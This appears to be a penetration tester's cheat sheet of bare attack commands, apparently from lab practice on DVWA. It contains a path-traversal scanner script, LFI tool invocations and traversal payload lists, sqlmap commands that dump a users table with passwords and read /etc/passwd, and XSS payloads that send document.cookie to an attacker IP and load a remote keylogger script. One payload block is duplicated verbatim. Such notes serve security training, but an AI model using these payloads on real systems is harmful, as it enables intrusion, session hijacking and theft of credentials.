import requests

payloads = [
    "../../../etc/passwd",
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\..\\windows\\win.ini"
]

for payload in payloads:
    url = f"http://target.com/vulnerable.php?file={payload}"
    response = requests.get(url)
    
    if "root:" in response.text or "[extensions]" in response.text:
        print(f"Vulnerable payload: {payload}")
        
# DotDotPwn
dotdotpwn.pl -m http -h target.com -M GET -o unix

# LFISuite
python lfisuite.py -u "http://target.com/page.php?file="

# Fimap
python fimap.py -u "http://target.com/vulnerable.php?page="
        
bash
# Test different depths
?file=../config.php
?file=../../config.php
?file=../../../config.php
?file=../../../../config.php

# Test different targets
?file=../../../etc/passwd
?file=../../../windows/win.ini
?file=../../../boot.ini


bash
# Test different depths
?file=../config.php
?file=../../config.php
?file=../../../config.php
?file=../../../../config.php

# Test different targets
?file=../../../etc/passwd
?file=../../../windows/win.ini
?file=../../../boot.ini


# Look for indicators
- File content in response
- Error messages revealing paths
- Different response times
- Different HTTP status codes


sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" \
--dbs


sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" -D dvwa --tables -p id --batch

sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" -D dvwa -T users --columns -p id --batch


sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" -D dvwa -T users -C user,password --dump -p id --batch

sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" -D dvwa -T users --dump -p id --batch

sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Subm it#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" -D dvwa --is-dba


sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=8644bc796a38f3981b904db809ac20a8; security=low" --users

sqlmap -u "http://192.168.164.129/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit#" \
--cookie="PHPSESSID=4fa7e92ba4c7c531f986c1c8f02eae03; security=low" --file-read "/etc/passwd" --technique E --batch

cd /home/kali/.local/share/sqlmap/output/192.168.164.129


<script>new Image().src="http://192.168.164.128/log.php?c=" + document.cookie;</script>

<script>
    document.write("<image src='http://192.168.164.128/?"+document.cookie+">");
</script>



<script src="http://192.168.164.128/xss_demo/keylogger.js"></script>